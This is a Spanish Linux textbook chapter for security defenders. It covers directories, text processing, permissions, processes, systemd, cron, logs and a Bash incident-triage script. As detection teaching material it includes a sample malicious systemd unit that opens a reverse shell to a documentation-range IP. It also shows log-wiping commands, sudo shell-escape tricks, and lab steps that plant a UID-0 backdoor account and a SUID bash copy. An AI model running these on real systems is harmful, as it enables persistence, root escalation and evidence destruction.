# Capítulo 7. Linux para defensores

**Nivel:** 🟢 Principiante → 🟡 Intermedio · **Tiempo estimado:** 10 horas · **Certificaciones relacionadas:** CompTIA Linux+, LPIC-1, Security+, CySA+, BTL1

## Lo que aprenderás

- Por qué Linux es imprescindible para un defensor (servidores, nube, contenedores, herramientas de seguridad).
- La **estructura de directorios** y dónde están las cosas importantes para la seguridad.
- Moverte por la terminal con soltura y **procesar texto** como un profesional: `grep`, `awk`, `sed`, `sort`, `uniq`, `find`, `xargs`, expresiones regulares.
- **Usuarios, grupos y permisos** (incluidos SUID, SGID, sticky bit, ACL y capacidades).
- **Procesos, servicios (systemd), cron** y gestión de paquetes.
- Dónde están los **logs** y cómo analizarlos.
- **Scripts en Bash** para automatizar tareas defensivas.

> 💡 **Analogía.** Si Windows es un coche automático con muchos botones en el salpicadero, Linux es un coche con el capó transparente: puedes ver y tocar cada pieza. Al principio intimida; después, no querrás otro para investigar.

---

## 7.1 ¿Por qué Linux?

- Más del **90 % de los servidores en la nube** y prácticamente todos los **contenedores** ejecutan Linux.
- Firewalls, routers, NAS, cámaras, dispositivos IoT y equipos de telecomunicaciones suelen llevar Linux por dentro.
- La mayoría de las **herramientas de seguridad** (Wazuh, Security Onion, Zeek, Suricata, Volatility, Velociraptor, YARA…) nacen o se ejecutan mejor en Linux.
- Los atacantes también lo conocen: *cryptominers*, *botnets*, ransomware para **VMware ESXi** y Linux, *webshells*…

### Distribuciones

| Familia | Distribuciones | Gestor de paquetes | Dónde las verás |
|---|---|---|---|
| **Debian** | Debian, **Ubuntu**, Kali, Linux Mint | `apt`, `dpkg` | Servidores, nube, laboratorios de seguridad |
| **Red Hat** | **RHEL**, Rocky Linux, AlmaLinux, Fedora, Amazon Linux | `dnf`/`yum`, `rpm` | Empresas, banca, administración |
| **SUSE** | SLES, openSUSE | `zypper` | Empresas (SAP) |
| **Alpine** | Alpine Linux | `apk` | **Contenedores** (imágenes mínimas) |
| **Arch** | Arch Linux, Manjaro | `pacman` | Escritorio de usuarios avanzados |

---

## 7.2 La estructura de directorios

En Linux **todo cuelga de una única raíz** `/` (no hay `C:\`, `D:\`). Y casi **todo es un fichero**: discos, procesos, información del kernel…

![Directorios clave de Linux para un defensor](img/linux-directorios.svg)

| Directorio | Contenido | Interés para seguridad |
|---|---|---|
| `/etc` | **Configuración** del sistema | `passwd`, `shadow`, `group`, `sudoers`, `ssh/sshd_config`, `crontab`, `hosts`, `ld.so.preload` |
| `/var/log` | **Logs** | `auth.log`/`secure`, `syslog`/`messages`, `audit/audit.log`, logs de servicios web |
| `/home/usuario` | Directorio personal de cada usuario | `.bash_history`, `.ssh/authorized_keys`, `.bashrc` (persistencia) |
| `/root` | Directorio personal de root | Igual que `/home`, pero de root |
| `/tmp`, `/var/tmp`, `/dev/shm` | Temporales, **escribibles por todos** | Lugar favorito del malware para soltar binarios |
| `/bin`, `/sbin`, `/usr/bin`, `/usr/sbin` | Programas del sistema | Binarios troyanizados, SUID |
| `/usr/lib`, `/lib` | Librerías | Rootkits de espacio de usuario |
| `/proc` | Sistema de ficheros **virtual** con información de procesos y kernel | `/proc/<PID>/exe`, `cmdline`, `environ`, `fd`, `net/tcp` |
| `/sys` | Información del kernel y dispositivos | |
| `/dev` | Dispositivos (discos `/dev/sda`, `/dev/nvme0n1`) | Adquisición forense |
| `/boot` | Kernel y cargador de arranque | Bootkits |
| `/opt`, `/srv` | Software adicional, datos de servicios | |
| `/var/www` | Webs (Apache/Nginx) | **Webshells** |
| `/etc/systemd/system`, `/lib/systemd/system` | Definición de servicios | Persistencia |

---

## 7.3 Primeros pasos en la terminal

### Anatomía de un comando

```
$ ls -la /etc
  │  │   └── argumento (sobre qué actúa)
  │  └────── opciones (cómo lo hace): -l = formato largo, -a = incluir ocultos
  └───────── comando
```

### Navegación y ficheros

| Comando | Qué hace | Ejemplo |
|---|---|---|
| `pwd` | ¿Dónde estoy? | `pwd` |
| `ls` | Listar | `ls -lah`, `ls -lt` (por fecha), `ls -la --time-style=full-iso` |
| `cd` | Cambiar de directorio | `cd /var/log`, `cd ~`, `cd -` |
| `cat`, `less`, `head`, `tail` | Ver ficheros | `tail -f /var/log/auth.log` (seguir en vivo) |
| `cp`, `mv`, `rm`, `mkdir` | Copiar, mover, borrar, crear directorio | `rm -i` pide confirmación |
| `touch` | Crear fichero vacío / cambiar fecha | |
| `file` | Tipo real del fichero | `file sospechoso` |
| `stat` | Metadatos y marcas de tiempo | `stat /etc/passwd` |
| `find` | Buscar ficheros | Ver abajo |
| `which`, `whereis` | Dónde está un programa | `which python3` |
| `man`, `--help` | Ayuda | `man find` |
| `history` | Historial de comandos | `history | tail -50` |

> 💡 **Trucos de productividad:** <kbd>Tab</kbd> autocompleta; <kbd>↑</kbd> recupera comandos; <kbd>Ctrl</kbd>+<kbd>R</kbd> busca en el historial; <kbd>Ctrl</kbd>+<kbd>C</kbd> cancela; <kbd>Ctrl</kbd>+<kbd>L</kbd> limpia la pantalla.

### Redirecciones y tuberías: el superpoder de Linux

La filosofía Unix: **programas pequeños que hacen una cosa bien y se encadenan**.

| Símbolo | Significado | Ejemplo |
|---|---|---|
| `\|` | Tubería: la salida de uno es la entrada del siguiente | `cat auth.log \| grep Failed` |
| `>` | Escribir salida en fichero (sobrescribe) | `ps aux > procesos.txt` |
| `>>` | Añadir al final | `echo "nota" >> casos.txt` |
| `2>` | Redirigir errores | `find / -name x 2>/dev/null` |
| `&>` | Salida y errores | `comando &> todo.log` |
| `<` | Leer entrada de un fichero | `sort < lista.txt` |
| `$( )` | Sustituir por la salida de un comando | `echo "Hoy es $(date +%F)"` |
| `&&` / `\|\|` | Ejecutar si el anterior tuvo éxito / falló | `apt update && apt upgrade` |

---

## 7.4 Procesar texto como un analista

El 80 % del trabajo con logs en Linux se hace con estas herramientas. Practícalas hasta que sean automáticas.

| Herramienta | Para qué | Ejemplos |
|---|---|---|
| `grep` | Buscar líneas que coinciden con un patrón | `grep -i "failed" auth.log` · `grep -v` (invertir) · `grep -c` (contar) · `grep -E` (regex extendida) · `grep -o` (solo la coincidencia) · `grep -r` (recursivo) · `grep -A2 -B2` (contexto) |
| `cut` | Cortar columnas por delimitador | `cut -d: -f1 /etc/passwd` |
| `awk` | Procesar columnas, filtrar, sumar | `awk '{print $1}' access.log` · `awk -F: '$3==0 {print $1}' /etc/passwd` |
| `sed` | Buscar y reemplazar, editar flujos | `sed 's/viejo/nuevo/g'` · `sed -n '10,20p'` |
| `sort` | Ordenar | `sort -n` (numérico) · `sort -r` (inverso) · `sort -k2` (por columna) · `sort -u` |
| `uniq` | Quitar duplicados consecutivos (usar tras `sort`) | `uniq -c` (contar) |
| `wc` | Contar líneas/palabras | `wc -l` |
| `tr` | Traducir/borrar caracteres | `tr 'A-Z' 'a-z'` · `tr -d '\r'` |
| `xargs` | Pasar la salida como argumentos a otro comando | `find . -name "*.php" \| xargs grep -l "eval("` |
| `jq` | Procesar **JSON** (logs cloud, APIs) | `jq '.records[] \| .eventName'` |
| `column` | Tabular | `column -t` |

### Desmontando el *one-liner* del capítulo 2

```bash
$ grep "Failed password" /var/log/auth.log \
    | grep -oE '([0-9]{1,3}\.){3}[0-9]{1,3}' \
    | sort | uniq -c | sort -rn | head
```

1. `grep "Failed password" /var/log/auth.log` → solo las líneas de contraseñas fallidas.
2. `grep -oE '([0-9]{1,3}\.){3}[0-9]{1,3}'` → extrae **solo** las direcciones IP (expresión regular: «1–3 cifras y un punto, tres veces, y 1–3 cifras»).
3. `sort` → ordena las IPs (para que las repetidas queden juntas).
4. `uniq -c` → cuenta cuántas veces aparece cada una.
5. `sort -rn` → ordena por número, de mayor a menor.
6. `head` → muestra las 10 primeras.

![Top de IPs con fallos de SSH](capturas/oneliner-ssh-top.svg)

### Más *one-liners* defensivos

```bash
# Usuarios atacados por fuerza bruta SSH
$ grep "Failed password" /var/log/auth.log | awk '{for(i=1;i<=NF;i++) if($i=="for") print $(i+1)}' | sort | uniq -c | sort -rn | head

# Inicios de sesión SSH correctos (¿alguno desde una IP extraña?)
$ grep "Accepted" /var/log/auth.log | awk '{print $1,$2,$3,$9,$11}'

# Top de IPs que más peticiones hacen al servidor web
$ awk '{print $1}' /var/log/nginx/access.log | sort | uniq -c | sort -rn | head

# Peticiones con códigos 4xx/5xx por IP (escáneres)
$ awk '$9 ~ /^[45]/ {print $1}' /var/log/nginx/access.log | sort | uniq -c | sort -rn | head

# Buscar intentos típicos de explotación web
$ grep -Ei "union.*select|/etc/passwd|\.\./\.\./|<script|cmd=|\$\{jndi:" /var/log/nginx/access.log

# User-Agents de herramientas de escaneo
$ grep -Ei "sqlmap|nikto|nmap|masscan|zgrab|gobuster|nuclei" /var/log/nginx/access.log | awk -F\" '{print $6}' | sort | uniq -c
```

### Expresiones regulares (regex) esenciales

| Patrón | Significa | Ejemplo |
|---|---|---|
| `.` | Cualquier carácter | `a.c` → abc, a1c |
| `*` / `+` / `?` | 0 o más / 1 o más / 0 o 1 | `ab+c` |
| `^` / `$` | Inicio / fin de línea | `^root:` |
| `[abc]` / `[^abc]` | Uno de / ninguno de | `[0-9]` |
| `{n,m}` | Entre n y m repeticiones | `[0-9]{1,3}` |
| `\b` | Límite de palabra | `\badmin\b` |
| `( )` y `\|` | Agrupar y alternativas | `(GET\|POST)` |
| `\.` | Un punto literal | `192\.168` |

> 🧪 **Práctica 7.1.** Descarga un log de ejemplo de acceso web (por ejemplo, los *datasets* públicos de SecRepo, <https://www.secrepo.com>) y responde: ¿qué IP hizo más peticiones? ¿Qué rutas devolvieron más 404? ¿Hay intentos de inyección SQL? ¿Qué *User-Agents* son de herramientas automáticas?

---

## 7.5 Usuarios y grupos

```bash
$ id                       # ¿quién soy y en qué grupos estoy?
uid=1000(analista) gid=1000(analista) groups=1000(analista),27(sudo)
$ whoami; who; w; last     # usuarios conectados y últimos inicios de sesión
$ lastb                    # inicios de sesión FALLIDOS (requiere root)
```

### `/etc/passwd`

Una línea por cuenta, separada por `:`:

```
analista:x:1000:1000:Analista SOC,,,:/home/analista:/bin/bash
│        │ │    │    │                │               └ shell
│        │ │    │    │                └ directorio personal
│        │ │    │    └ descripción (GECOS)
│        │ │    └ GID (grupo principal)
│        │ └ UID (0 = root)
│        └ x = la contraseña está en /etc/shadow
└ nombre de usuario
```

> 🔍 **Detección.** Revisa periódicamente:
> ```bash
> $ awk -F: '$3==0 {print $1}' /etc/passwd          # cuentas con UID 0 (¡solo debería salir root!)
> $ awk -F: '$7 !~ /(nologin|false)/ {print $1,$7}' /etc/passwd   # cuentas con shell interactiva
> $ sudo awk -F: '$2=="" {print $1}' /etc/shadow    # cuentas SIN contraseña
> $ getent group sudo wheel                          # quién es administrador
> ```
> Una segunda cuenta con UID 0 (por ejemplo, `sysadm:x:0:0`) es una técnica clásica de persistencia (ATT&CK T1136.001).

### `/etc/shadow` y `/etc/group`

`/etc/shadow` guarda los hashes (solo legible por root) y la política de caducidad; `/etc/group` los grupos y sus miembros.

| Comando | Función |
|---|---|
| `useradd -m -s /bin/bash ana` / `adduser ana` | Crear usuario |
| `passwd ana` | Cambiar contraseña |
| `usermod -aG sudo ana` | Añadir a un grupo |
| `usermod -L ana` / `passwd -l ana` | Bloquear cuenta |
| `chage -l ana` | Ver caducidad de contraseña |
| `userdel -r ana` | Borrar usuario y su home |

### sudo

`sudo` permite ejecutar comandos como root (u otro usuario) según `/etc/sudoers` y `/etc/sudoers.d/`. Edítalo **siempre** con `visudo` (comprueba la sintaxis).

```bash
$ sudo -l        # ¿qué puedo ejecutar con sudo?
```

```
# /etc/sudoers.d/operadores
%operadores ALL=(root) /usr/bin/systemctl restart nginx    # bien: comando concreto
backup      ALL=(ALL) NOPASSWD: ALL                       # mal: root total sin contraseña
dev         ALL=(root) /usr/bin/vim /etc/nginx/nginx.conf  # ¡peligroso! vim permite abrir una shell (:!bash)
```

> ⚠️ **Cuidado.** Muchos programas permiten «escapar» a una shell (`vim`, `less`, `find`, `awk`, `python`, `tar`…). Dar `sudo` sobre ellos equivale a dar root. El proyecto **GTFOBins** (<https://gtfobins.github.io>) los documenta: úsalo para **auditar** tus reglas de sudo.

---

## 7.6 Permisos

```
$ ls -l /etc/shadow /usr/bin/passwd /tmp -d
-rw-r-----  1 root shadow  1342 dic  7 09:00 /etc/shadow
-rwsr-xr-x  1 root root   64152 may 30  2024 /usr/bin/passwd
drwxrwxrwt 18 root root    4096 dic  7 11:02 /tmp
```

![Cómo leer los permisos en Linux](img/linux-permisos.svg)

| Posición | Significado |
|---|---|
| 1.º carácter | Tipo: `-` fichero, `d` directorio, `l` enlace, `c`/`b` dispositivo, `s` socket, `p` tubería |
| 2–4 | Permisos del **propietario** (*user*) |
| 5–7 | Permisos del **grupo** |
| 8–10 | Permisos de **otros** (todos los demás) |

| Permiso | En un fichero | En un directorio | Valor octal |
|---|---|---|---|
| `r` | Leer el contenido | Listar el contenido | 4 |
| `w` | Modificar | Crear/borrar ficheros dentro | 2 |
| `x` | Ejecutar | Entrar (`cd`) | 1 |

Ejemplos octales: `755` = `rwxr-xr-x` · `644` = `rw-r--r--` · `600` = `rw-------` · `700` = `rwx------`.

```bash
$ chmod 600 ~/.ssh/id_ed25519      # clave privada: solo el dueño
$ chmod 750 /opt/app               # dueño todo, grupo lee/entra, otros nada
$ chown root:root /etc/cron.d/backup
$ umask                            # permisos por defecto al crear ficheros (022 → 644/755)
```

### Permisos especiales

| Permiso | Símbolo | Efecto | Riesgo |
|---|---|---|---|
| **SUID** (4000) | `s` en el dueño (`rwsr-xr-x`) | El programa se ejecuta **con los permisos del dueño** (normalmente root), lo lance quien lo lance | Un binario SUID vulnerable o «escapable» = **escalada a root** |
| **SGID** (2000) | `s` en el grupo | Se ejecuta con el grupo del fichero; en directorios, los ficheros nuevos heredan el grupo | Similar, con grupos |
| **Sticky bit** (1000) | `t` en otros (`rwxrwxrwt`) | En un directorio, solo el dueño de un fichero puede borrarlo | Por eso `/tmp` lo tiene |

```bash
# Inventario de binarios SUID/SGID (compáralo con una línea base: ¡los nuevos son sospechosos!)
$ sudo find / -xdev \( -perm -4000 -o -perm -2000 \) -type f -exec ls -l {} \; 2>/dev/null

# Ficheros y directorios escribibles por todos (fuera de /tmp, /proc…)
$ sudo find / -xdev -type f -perm -0002 -not -path "/proc/*" 2>/dev/null
```

![Buscando binarios SUID](capturas/find-suid.svg)

### ACL y capacidades

- **ACL** (*Access Control Lists*): permisos más finos que dueño/grupo/otros. `getfacl fichero`, `setfacl -m u:ana:r fichero`. Un `+` al final de los permisos en `ls -l` indica que hay ACL.
- **Capacidades** (*capabilities*): dividen los poderes de root en trozos (`cap_net_bind_service` para usar puertos < 1024, `cap_net_raw` para capturar tráfico…). `getcap -r / 2>/dev/null` lista los binarios con capacidades. Un `python3` con `cap_setuid+ep` es una escalada a root inmediata.
- **Atributos**: `chattr +i fichero` lo hace **inmutable** (ni root puede modificarlo sin quitar el atributo). Algunos malware lo usan para que no puedas borrar su persistencia: compruébalo con `lsattr`.

---

## 7.7 Procesos y servicios

### Procesos

```bash
$ ps aux                         # todos los procesos
$ ps -eo pid,ppid,user,lstart,cmd --sort=start_time | tail   # los más recientes
$ pstree -p                      # árbol
$ top / htop                     # en tiempo real
$ kill -9 PID                    # matar (¡en un incidente, mejor primero recoger evidencias!)
$ lsof -p PID                    # ficheros y conexiones abiertos por un proceso
$ lsof -i :4444                  # qué proceso usa un puerto
```

`/proc/<PID>/` es una mina de oro para investigar un proceso sospechoso:

| Ruta | Contenido |
|---|---|
| `/proc/PID/exe` | Enlace al ejecutable. Si pone **`(deleted)`**, el binario se borró del disco tras ejecutarse: **muy sospechoso** (y puedes recuperarlo con `cp /proc/PID/exe /tmp/recuperado`) |
| `/proc/PID/cmdline` | Línea de comandos completa (separada por `\0`) |
| `/proc/PID/environ` | Variables de entorno |
| `/proc/PID/cwd` | Directorio de trabajo |
| `/proc/PID/fd/` | Descriptores de fichero abiertos (incluidos sockets) |
| `/proc/PID/maps` | Mapa de memoria (librerías cargadas) |
| `/proc/PID/status` | Estado, UID, capacidades |

```bash
$ ls -l /proc/*/exe 2>/dev/null | grep deleted     # procesos cuyo binario fue borrado
```

### systemd y servicios

**systemd** es el sistema de inicio de casi todas las distribuciones modernas (PID 1). Gestiona servicios (*units*), temporizadores, montajes, logs (journald)…

| Comando | Función |
|---|---|
| `systemctl status nginx` | Estado de un servicio |
| `systemctl start/stop/restart nginx` | Arrancar/parar/reiniciar |
| `systemctl enable/disable nginx` | Arrancar (o no) al inicio |
| `systemctl list-units --type=service --state=running` | Servicios en ejecución |
| `systemctl list-unit-files --state=enabled` | Servicios habilitados |
| `systemctl list-timers --all` | Temporizadores (el «cron» de systemd) |
| `systemctl cat nombre` | Ver la definición de un servicio |

Un servicio malicioso típico (persistencia, ATT&CK T1543.002):

```ini
# /etc/systemd/system/dbus-update.service   ← nombre que intenta parecer legítimo
[Unit]
Description=D-Bus update service
[Service]
ExecStart=/bin/bash -c 'bash -i >& /dev/tcp/203.0.113.77/443 0>&1'
Restart=always
[Install]
WantedBy=multi-user.target
```

> 🔍 **Detección.** Busca servicios y *timers* creados recientemente o con rutas raras:
> ```bash
> $ find /etc/systemd /lib/systemd /usr/lib/systemd ~/.config/systemd -name "*.service" -o -name "*.timer" -newermt "-7 days" 2>/dev/null
> $ grep -rE "ExecStart=.*(/tmp|/dev/shm|curl|wget|bash -i|nc )" /etc/systemd/ /lib/systemd/ 2>/dev/null
> ```

### cron

```bash
$ crontab -l                     # cron del usuario actual
$ sudo crontab -l -u www-data    # de otro usuario
$ ls -la /etc/cron.* /etc/crontab /var/spool/cron/crontabs/
```

```
# minuto hora día mes día_semana  comando
  */5    *    *   *   *           /usr/local/bin/backup.sh
  @reboot                         /tmp/.x/kworker       ← sospechoso: binario en /tmp al arrancar
```

### Gestión de paquetes y verificación de integridad

```bash
# Debian/Ubuntu
$ sudo apt update && apt list --upgradable
$ sudo apt upgrade
$ dpkg -l | grep openssh
$ sudo debsums -s                     # ficheros de paquetes MODIFICADOS (instalar debsums)
$ dpkg -V                            # verificación integrada

# RHEL/Rocky/Alma
$ sudo dnf check-update
$ sudo dnf upgrade
$ rpm -qa | grep openssh
$ rpm -Va                             # verifica todos los paquetes: un "5" = hash cambiado
```

> 🔍 **Detección.** Si `rpm -Va` o `debsums` dicen que `/usr/bin/ps`, `/usr/bin/ls`, `/usr/sbin/sshd` o `/bin/login` han cambiado sin actualización, sospecha de un **rootkit** o binario troyanizado.

---

## 7.8 Los logs de Linux

Hay dos sistemas de logs conviviendo:

1. **journald** (systemd): logs binarios, se consultan con `journalctl`.
2. **rsyslog / syslog-ng**: logs de texto en `/var/log`, y reenvío a un SIEM.

| Log (Debian/Ubuntu) | Log (RHEL) | Contenido |
|---|---|---|
| `/var/log/auth.log` | `/var/log/secure` | **Autenticación**: SSH, sudo, su, PAM |
| `/var/log/syslog` | `/var/log/messages` | Mensajes generales del sistema |
| `/var/log/kern.log` | (en messages) | Kernel (incluye logs de firewall si se configuran) |
| `/var/log/audit/audit.log` | igual | **auditd**: auditoría detallada (cap. 8) |
| `/var/log/apt/history.log`, `/var/log/dpkg.log` | `/var/log/dnf.log` | Instalación de paquetes |
| `/var/log/nginx/`, `/var/log/apache2/` | `/var/log/httpd/` | Servidores web |
| `/var/log/wtmp` (`last`), `/var/log/btmp` (`lastb`), `/var/log/lastlog` (`lastlog`) | igual | Inicios de sesión (binarios) |
| `~/.bash_history` | igual | Historial de comandos de cada usuario |

```bash
$ journalctl -u ssh --since "2026-12-07 10:00" --until "2026-12-07 12:00"
$ journalctl -p err -b              # errores desde el último arranque
$ journalctl _UID=33 --since today   # todo lo generado por www-data (UID 33)
$ journalctl -f                      # en vivo
$ journalctl -o json-pretty -n 1     # formato JSON (para enviar a SIEM)
$ journalctl --list-boots            # arranques registrados
```

### Leer una línea de `auth.log`

```
Dec  7 10:41:19 srv-lnx01 sshd[2310]: Failed password for invalid user admin from 203.0.113.77 port 40112 ssh2
│               │         │     │      └ mensaje
│               │         │     └ PID
│               │         └ programa
│               └ equipo
└ fecha y hora (¡sin año ni zona horaria en el formato clásico! → sincroniza NTP y usa formatos ISO)
```

Mensajes de `sshd` que debes reconocer:

| Mensaje | Significado |
|---|---|
| `Accepted password for X from IP` | Login correcto con contraseña |
| `Accepted publickey for X from IP` | Login correcto con clave |
| `Failed password for X from IP` | Contraseña incorrecta para usuario existente |
| `Failed password for invalid user X` / `Invalid user X from IP` | Usuario **inexistente** (típico de escáneres) |
| `Connection closed by authenticating user` | Abandono durante la autenticación |
| `Disconnected from user X` | Fin de sesión |
| `sudo: ana : TTY=pts/0 ; PWD=/home/ana ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow` | Uso de sudo (¡y qué comando!) |
| `su: (to root) ana on pts/0` | Cambio de usuario |

> ⚠️ **Cuidado — anti-forense.** Los atacantes borran o manipulan logs (`> /var/log/auth.log`, `history -c`, `unset HISTFILE`, `export HISTFILE=/dev/null`). Por eso **los logs deben enviarse en tiempo real a un servidor central** (SIEM) donde el atacante no pueda tocarlos. Un hueco en los logs (o un `.bash_history` enlazado a `/dev/null`) es en sí mismo un indicador.

---

## 7.9 Red en Linux (repaso aplicado)

```bash
$ ip -br a                        # IPs resumidas
$ ss -tulpn                       # escuchando
$ ss -tnp state established       # conexiones establecidas con proceso
$ sudo lsof -i -P -n | grep ESTABLISHED
$ cat /etc/hosts                  # ¿redirecciones de nombres manipuladas?
$ cat /etc/resolv.conf            # ¿qué DNS usa?
$ sudo nft list ruleset           # reglas de firewall (nftables)
$ sudo iptables -L -n -v          # reglas iptables (legacy)
```

---

## 7.10 Bash scripting para defensores

Un script es una lista de comandos guardada en un fichero. Ejemplo: un **script de triaje rápido** que recoge información de un servidor sospechoso (versión simplificada de lo que harás en respuesta a incidentes, cap. 28):

```bash
#!/usr/bin/env bash
# triaje-linux.sh — recogida rápida de información volátil (ejecutar como root)
set -euo pipefail
OUT="/tmp/triaje_$(hostname)_$(date +%Y%m%d_%H%M%S)"
mkdir -p "$OUT"

echo "[*] Guardando en $OUT"
date -u                         > "$OUT/00_fecha_utc.txt"
uname -a                        > "$OUT/01_sistema.txt"
uptime                         >> "$OUT/01_sistema.txt"
who -a                          > "$OUT/02_usuarios_conectados.txt"
last -Faiw | head -100          > "$OUT/03_ultimos_logins.txt"
ps -eo pid,ppid,user,lstart,cmd --forest > "$OUT/04_procesos.txt"
ls -l /proc/*/exe 2>/dev/null | grep -i deleted > "$OUT/05_binarios_borrados.txt" || true
ss -tulpn                       > "$OUT/06_puertos_escucha.txt"
ss -tanp                        > "$OUT/07_conexiones.txt"
ip a; ip route; ip neigh        > "$OUT/08_red.txt" 2>&1
for u in $(cut -d: -f1 /etc/passwd); do
  crontab -l -u "$u" 2>/dev/null | sed "s/^/[$u] /"
done                            > "$OUT/09_crontabs.txt"
ls -la /etc/cron.* /etc/systemd/system > "$OUT/10_persistencia.txt" 2>&1
find / -xdev -type f -mtime -2 \( -path /proc -o -path /sys \) -prune -o -print 2>/dev/null | head -2000 > "$OUT/11_ficheros_ultimas_48h.txt"
find /tmp /var/tmp /dev/shm -type f -exec ls -la {} \; > "$OUT/12_temporales.txt" 2>/dev/null
cat /root/.ssh/authorized_keys /home/*/.ssh/authorized_keys > "$OUT/13_authorized_keys.txt" 2>/dev/null || true

tar czf "$OUT.tar.gz" -C /tmp "$(basename "$OUT")"
sha256sum "$OUT.tar.gz" | tee "$OUT.tar.gz.sha256"
echo "[+] Listo: $OUT.tar.gz"
```

Elementos de Bash que aparecen:

| Elemento | Significado |
|---|---|
| `#!/usr/bin/env bash` | *Shebang*: qué intérprete ejecuta el script |
| `set -euo pipefail` | Parar ante errores y variables sin definir (scripts más seguros) |
| `VAR="valor"` / `"$VAR"` | Variables (entre comillas siempre) |
| `$(comando)` | Sustitución de comandos |
| `for x in …; do …; done` | Bucle |
| `if [ cond ]; then …; fi` | Condicional |
| `\|\| true` | No fallar si el comando no devuelve resultados |

```bash
$ chmod +x triaje-linux.sh
$ sudo ./triaje-linux.sh
```

> ⚠️ **Cuidado.** En un incidente real, **ejecutar comandos en el sistema comprometido modifica evidencias** y el atacante podría haber troyanizado `ps` o `ls`. Los profesionales usan binarios estáticos de confianza traídos en un USB o herramientas como **UAC** (*Unix-like Artifacts Collector*) o **Velociraptor** (cap. 29). Pero este script es un excelente ejercicio para entender **qué** se recoge y **por qué**.

---

## 7.11 Práctica integrada

> 🧪 **Práctica 7.2 — Caza en tu servidor.** En SRV-LNX01:
> 1. Crea un usuario «persistente» malicioso: `sudo useradd -o -u 0 -g 0 -M -s /bin/bash sysupdate`. Luego **detéctalo** con los comandos del apartado 7.5. Bórralo después (`sudo userdel sysupdate`).
> 2. Añade un cron sospechoso para `www-data` que ejecute `/tmp/.x`. Detéctalo listando todas las crontabs.
> 3. Copia `/bin/bash` a `/tmp/.b` y ponle SUID (`chmod u+s`). Detéctalo con `find -perm -4000`. ¿Por qué es gravísimo? (Pista: `/tmp/.b -p`). Bórralo.
> 4. Observa todo lo anterior en **Wazuh** (FIM y reglas de auditoría): ¿qué se detectó solo? ¿Qué no?

> 🧪 **Práctica 7.3 — OverTheWire Bandit.** Completa los niveles 0–20 del juego **Bandit** (<https://overthewire.org/wargames/bandit/>): es la mejor forma divertida de aprender la terminal.

## Resumen

- Linux es la base de servidores, nube, contenedores y herramientas de seguridad.
- Directorios clave: `/etc` (configuración), `/var/log` (logs), `/home` y `/root`, `/tmp` y `/dev/shm` (malware), `/proc` (procesos).
- Domina las **tuberías** y `grep`, `awk`, `sed`, `sort`, `uniq`, `find`, `xargs`, `jq` y las **regex**.
- Revisa cuentas con **UID 0**, shells interactivas, **sudoers** (GTFOBins), binarios **SUID**, capacidades y atributos inmutables.
- Persistencia típica: **cron**, **servicios/timers de systemd**, `authorized_keys`, `.bashrc`.
- Logs en `auth.log`/`secure`, `syslog`/`messages`, `journalctl`; envíalos a un SIEM porque **el atacante los borrará**.
- `/proc/PID/exe (deleted)` y binarios del sistema modificados (`rpm -Va`, `debsums`) son señales de alarma.

## Autoevaluación

1. ¿Qué hace `chmod 640 fichero`? Escríbelo en notación `rwx`.
2. ¿Qué comando lista las cuentas con UID 0?
3. ¿Por qué dar `sudo` sobre `less` equivale a dar root?
4. Escribe un *one-liner* que muestre las 5 rutas más pedidas en `access.log`.
5. ¿Qué significa `/proc/1234/exe -> /tmp/x (deleted)`?
6. ¿Dónde mirarías la persistencia de un atacante en Linux? Nombra cinco lugares.
7. ¿Por qué no basta con revisar los logs locales tras un incidente?

<details>
<summary><strong>Soluciones</strong></summary>

1. `rw-r-----`: dueño lee y escribe; grupo lee; otros nada.
2. `awk -F: '$3==0 {print $1}' /etc/passwd`
3. Porque desde `less` puedes ejecutar comandos con `!bash`, y se ejecutarían como root.
4. `awk '{print $7}' access.log | sort | uniq -c | sort -rn | head -5`
5. Que el proceso 1234 se lanzó desde `/tmp/x` y ese fichero fue borrado después (táctica de evasión típica de malware). El binario aún puede recuperarse copiando `/proc/1234/exe`.
6. Crontabs (`/etc/cron*`, `/var/spool/cron`), servicios y timers de systemd, `~/.ssh/authorized_keys`, `~/.bashrc`/`~/.profile`/`/etc/profile.d`, `/etc/rc.local`, `/etc/ld.so.preload`, cuentas nuevas en `/etc/passwd`, módulos del kernel, binarios SUID.
7. Porque el atacante con privilegios puede borrarlos o alterarlos; hay que enviarlos en tiempo real a un sistema central protegido.
</details>

## Referencias

- William Shotts, *The Linux Command Line* (gratuito: <https://linuxcommand.org/tlcl.php>).
- OverTheWire, *Bandit*: <https://overthewire.org/wargames/bandit/>
- GTFOBins: <https://gtfobins.github.io>
- Hal Pomeranz, *Linux Forensics* (SANS FOR577) — material y charlas públicas.
- CompTIA Linux+ XK0-005/006 y LPI LPIC-1 *objetivos de examen*.
